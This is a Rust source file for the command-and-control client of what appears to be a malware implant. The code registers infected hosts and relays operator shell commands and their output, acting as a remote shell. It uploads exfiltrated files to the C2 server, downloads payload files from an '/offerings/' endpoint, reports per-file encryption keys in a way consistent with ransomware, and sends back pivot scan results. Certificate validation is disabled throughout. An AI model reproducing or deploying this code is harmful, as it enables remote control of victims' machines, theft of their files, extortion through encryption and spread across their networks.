use reqwest::blocking::Client;
use serde::{Deserialize, Serialize};
use std::time::Duration;

use crate::config;

/// HTTP client wrapper for C2 communication.
pub struct C2Client {
    client: Client,
    pub base_url: String, // Public for clones
    pub c2_public_key: Mutex<Option<String>>,
}

use std::sync::Mutex;

#[derive(Serialize)]
pub struct RegisterPayload {
    pub id: String,
    pub os: String,
    pub hostname: String,
}

#[derive(Deserialize, Debug)]
pub struct RegisterResponse {
    pub status: String,
    pub agent_id: String,
    pub public_key: String,
}

#[derive(Serialize)]
pub struct CheckinPayload {
    pub id: String,
}

#[derive(Deserialize, Debug, Clone)]
pub struct CommandItem {
    #[serde(rename = "type")]
    pub cmd_type: String,
    pub args: String,
}

#[derive(Serialize)]
pub struct ShellOutput {
    pub agent: String,
    pub data: String,
}

impl C2Client {
    /// Create a new C2 client. base_url is read from compiled config.
    pub fn new() -> Self {
        let client = Client::builder()
            .timeout(Duration::from_secs(15))
            .danger_accept_invalid_certs(true)
            .build()
            .expect("Failed to build HTTP client");

        C2Client {
            client,
            base_url: config::C2_URL.to_string(),
            c2_public_key: Mutex::new(None),
        }
    }

    /// Create a C2Client with a specific URL (used by spawned threads).
    pub fn with_url(url: &str) -> Self {
        let client = Client::builder()
            .timeout(Duration::from_secs(15))
            .danger_accept_invalid_certs(true)
            .build()
            .expect("Failed to build HTTP client");

        C2Client {
            client,
            base_url: url.to_string(),
            c2_public_key: Mutex::new(None),
        }
    }

    /// Clone the base URL for thread-safe sharing.
    pub fn base_url_clone(&self) -> String {
        self.base_url.clone()
    }

    /// Register with the C2 server. Returns the public key PEM on success.
    pub fn register(&self, id: &str, os_name: &str, hostname: &str) -> Result<RegisterResponse, String> {
        let payload = RegisterPayload {
            id: id.to_string(),
            os: os_name.to_string(),
            hostname: hostname.to_string(),
        };

        let resp = self.client
            .post(format!("{}/register", self.base_url))
            .json(&payload)
            .send()
            .map_err(|e| format!("register request failed: {}", e))?;

        let mut resp_obj = resp.json::<RegisterResponse>()
            .map_err(|e| format!("register response parse failed: {}", e))?;

        let mut key_lock = self.c2_public_key.lock().unwrap();
        *key_lock = Some(resp_obj.public_key.clone());

        Ok(resp_obj)
    }

    /// Check in with the C2. Returns a list of pending commands.
    pub fn checkin(&self, id: &str) -> Result<Vec<CommandItem>, String> {
        let payload = CheckinPayload { id: id.to_string() };

        let resp = self.client
            .post(format!("{}/checkin", self.base_url))
            .json(&payload)
            .send()
            .map_err(|e| format!("checkin failed: {}", e))?;

        resp.json::<Vec<CommandItem>>()
            .map_err(|e| format!("checkin parse failed: {}", e))
    }

    /// Poll for shell commands from the operator.
    pub fn shell_get_cmd(&self, agent_id: &str) -> Result<String, String> {
        let resp = self.client
            .get(format!("{}/shell/cmd?agent={}", self.base_url, agent_id))
            .send()
            .map_err(|e| format!("shell cmd poll failed: {}", e))?;

        let body: serde_json::Value = resp.json()
            .map_err(|e| format!("shell cmd parse failed: {}", e))?;

        Ok(body["cmd"].as_str().unwrap_or("").to_string())
    }

    /// Send shell output to the C2 server.
    pub fn shell_put_output(&self, agent_id: &str, data: &str) -> Result<(), String> {
        let payload = ShellOutput {
            agent: agent_id.to_string(),
            data: data.to_string(),
        };

        self.client
            .post(format!("{}/shell/output", self.base_url))
            .json(&payload)
            .send()
            .map_err(|e| format!("shell output send failed: {}", e))?;

        Ok(())
    }

    /// Upload exfiltrated file to C2.
    pub fn exfil_file(&self, agent_id: &str, filename: &str, data: Vec<u8>, md5_hash: &str) -> Result<(), String> {
        let form = reqwest::blocking::multipart::Form::new()
            .text("agent", agent_id.to_string())
            .text("hash", md5_hash.to_string())
            .part("file", reqwest::blocking::multipart::Part::bytes(data)
                .file_name(filename.to_string())
                .mime_str("application/octet-stream")
                .map_err(|e| format!("multipart error: {}", e))?);

        self.client
            .post(format!("{}/exfil", self.base_url))
            .multipart(form)
            .send()
            .map_err(|e| format!("exfil upload failed: {}", e))?;

        Ok(())
    }
    /// Download a file from C2's /offerings/ endpoint.
    pub fn download_file(&self, remote_name: &str, local_path: &str) -> Result<(), String> {
        let resp = self.client
            .get(format!("{}/offerings/{}", self.base_url, remote_name))
            .send()
            .map_err(|e| format!("download request failed: {}", e))?;

        if !resp.status().is_success() {
            return Err(format!("download failed with status: {}", resp.status()));
        }

        let bytes = resp.bytes().map_err(|e| format!("failed to read download bytes: {}", e))?;
        std::fs::write(local_path, bytes).map_err(|e| format!("failed to save file: {}", e))?;

        Ok(())
    }

    /// Report an encrypted file key to C2.
    pub fn send_encrypt_result(&self, agent_id: &str, path: &str, enc_key_b64: &str) -> Result<(), String> {
        let payload = serde_json::json!({
            "agent": agent_id,
            "path": path,
            "enc_key": enc_key_b64,
        });

        self.client
            .post(format!("{}/encrypt/result", self.base_url))
            .json(&payload)
            .send()
            .map_err(|e| format!("encrypt result send failed: {}", e))?;

        Ok(())
    }

    /// Report pivot scan results back to C2.
    pub fn send_pivot_result(&self, agent_id: &str, subnet: &str, results: Vec<String>) -> Result<(), String> {
        let payload = serde_json::json!({
            "agent": agent_id,
            "subnet": subnet,
            "results": results,
        });

        self.client
            .post(format!("{}/pivot/result", self.base_url))
            .json(&payload)
            .send()
            .map_err(|e| format!("pivot result send failed: {}", e))?;

        Ok(())
    }
}
